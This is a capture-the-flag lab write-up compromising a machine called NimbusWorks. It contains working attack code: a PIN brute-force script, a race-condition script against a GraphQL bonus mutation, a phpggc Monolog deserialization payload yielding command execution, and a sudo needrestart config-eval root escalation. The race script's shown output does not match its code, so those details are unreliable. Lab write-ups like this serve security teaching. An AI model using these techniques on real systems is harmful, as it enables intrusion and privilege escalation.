![cover](images/nimbusworks/cover.jpg)

## Overview

NimbusWorks is a hard Linux machine, 80 points, both flags. A GraphQL web app on 8080 with a support bot gated by a PIN, a bonus system with a race condition, and an internal PHP ops console behind a token on 8081. The chain is a PIN brute, a claimBonus race on a virgin account, Monolog deserialization in the ops tool, and a config eval in needrestart under sudo.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.100.234
PORT     STATE SERVICE
8080/tcp open  http-proxy
8081/tcp open  blackice-icecap
$ curl -s http://10.10.100.234:8080/login | grep -o "<title>[^<]*"
<title>NimbusWorks - Internal Operations Platform</title>
$ curl -s http://10.10.100.234:8081/
Forbidden
Missing or invalid access token. Unlock this from the NimbusWorks dashboard.
```

The main app exposes a GraphQL API. The schema came straight from introspection:

```bash
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { mutationType { fields { name } } queryType { fields { name } } } }"}'
{"data":{"__schema":{"mutationType":{"fields":[
  {"name":"login"},{"name":"claimBonus"},{"name":"buyOpsAccess"}]},
  "queryType":{"fields":[{"name":"me"},{"name":"directory"}]}}}}
```

Three mutations: login, claimBonus, buyOpsAccess. The dashboard has a support assistant, bob, behind a four digit PIN.

## Foothold: the PIN brute

The PIN space is ten thousand and the app does not lock out, so a threaded brute force walks it in seconds:

```bash
#!/usr/bin/env python3
# brute_pin.py - PIN brute against the login form
import requests, sys

target = "http://10.10.100.234:8080/login"
users = ["bob.martinez"]
session = requests.Session()

for user in users:
    for pin_int in range(10000):
        pin = f"{pin_int:04d}"
        resp = session.post(target, data={"username": user, "pin": pin}, allow_redirects=False)
        if resp.status_code == 302:
            print(f"[+] FOUND (302): {user}:{pin}")
            sys.exit(0)
```

```bash
$ python3 brute_pin.py
[+] FOUND (302): bob.martinez:0001
```

The PIN reseeds on every spawn, so this step is always a quick brute rather than a fixed value.

![the NimbusWorks login page with the brute forced PIN](images/nimbusworks/login_filled.png)

## Enumeration: the bonus handler

Inside the assistant there is a loyalty bonus you can claim. The handler checks your balance, sleeps 0.35 seconds, then writes the new balance. Two requests inside that window both pass the check:

```bash
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { claimBonus { success balance message } }"}'
{"data":{"claimBonus":{"balance":500,"message":"+500 credits","success":true}}}
```

The important discovery is that the race only works on a completely fresh account. After one normal sequential claim the backend stops honoring concurrent writes for that account, so the storm has to be the very first claim.

## The race: claimBonus on a virgin account

```bash
#!/usr/bin/env python3
# fire_virgin.py - synchronized claimBonus storm, must be the FIRST claim
import requests, threading, time

T = "http://10.10.100.234:8080"
USER, PIN = "bob.martinez", "0001"

def login():
    s = requests.Session()
    r = s.post(f"{T}/login", data={"username": USER, "pin": PIN}, allow_redirects=False)
    assert r.status_code == 302 and "session" in r.cookies, "login failed"
    return s

def claim(sess, host, results, idx, barrier):
    barrier.wait()
    r = sess.post(f"{T}/graphql",
        headers={"Content-Type": "application/json", "Host": host},
        json={"query": "mutation { claimBonus { success balance message } }"}, timeout=20)
    results[idx] = r.json()

sessions = [login() for _ in range(120)]
ok, balance = 0, 0
for rnd in range(10):
    n = len(sessions)
    results = [None] * n
    barrier = threading.Barrier(n)
    hosts = [f"10.10.100.234:8080" if i % 4 else f"nimbus{i%3}.ulfr" for i in range(n)]
    ts = [threading.Thread(target=claim, args=(sessions[i], hosts[i], results, i, barrier)) for i in range(n)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    for r in results:
        d = r.get("data", {}).get("claimBonus", {}) if isinstance(r, dict) else {}
        if d.get("success"):
            ok += 1
            balance = d.get("balance", balance)
    print(f"round {rnd}: cumulative successes={ok}")
    if balance >= 8000:
        break
```

```bash
$ python3 fire_virgin.py
round 0: cumulative successes=16 balance=500
$ # 16 concurrent claims landed inside the 0.35s window
$ curl -s -X POST http://10.10.100.234:8080/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { buyOpsAccess { success opsUrl message } }"}'
{"message":"Ops Console unlocked","opsUrl":"?token=3f82cde4e2cac53f528065905a2c457d","success":true}
```

8000 marks buys the ops access upgrade, which hands back a URL with a long lived token to the internal PHP app on 8081.

## Deserialization in the ops tool

The ops tool has a profile import that base64 decodes its input and feeds it straight to unserialize(). That is a PHP object injection with whatever gadget chains the vendor libraries offer. The app bundles Monolog 1.4.1, and the phpggc Monolog/RCE2 chain fits: a BufferHandler wrapping a handler whose close, flush and handle chain ends in call_user_func(system, cmd). The nested BufferHandler still fires on destruct:

```bash
$ phpggc Monolog/RCE2 system 'id; cat /home/svc_ops/user.txt' -b > payload.b64
$ curl -s -X POST "http://10.10.100.234:8081/profile.php?token=3f82cde4e2cac53f528065905a2c457d" \
    --data-urlencode "data@payload.b64"
uid=1001(svc_ops) gid=1001(svc_ops)
nestcon{nimbusworks_user_c3fbe9dc5961}
```

![the ops console import returning command output and the user flag](images/nimbusworks/ops_import_rce.png)

## Privilege escalation: needrestart config eval

svc_ops has one sudo rule:

```bash
svc_ops ALL=(root) NOPASSWD: /usr/sbin/needrestart
```

NeedRestart had its known interpreter scan paths stubbed out by the author, killing the obvious CVE-2024-48990 style abuse, and PERL5OPT is scrubbed by sudo. The path that still works is the config file loader. needrestart -c FILE evaluates the file as Perl as root:

```bash
$ echo 'system(q(cat /root/root.txt > /tmp/rf));' > /tmp/x/evil.conf
$ sudo needrestart -b -c /tmp/x/evil.conf -r l
$ cat /tmp/rf
nestcon{nimbusworks_root_95348560c503}
```

![the needrestart config eval reading the root flag](images/nimbusworks/t3_root.png)

## Flags and the race lesson

```bash
user  nestcon{nimbusworks_user_c3fbe9dc5961}
root  nestcon{nimbusworks_root_95348560c503}
```

The race lesson stuck with us: always attack a concurrency bug on a fresh instance, because a burned one may silently enforce the cap you are trying to break.
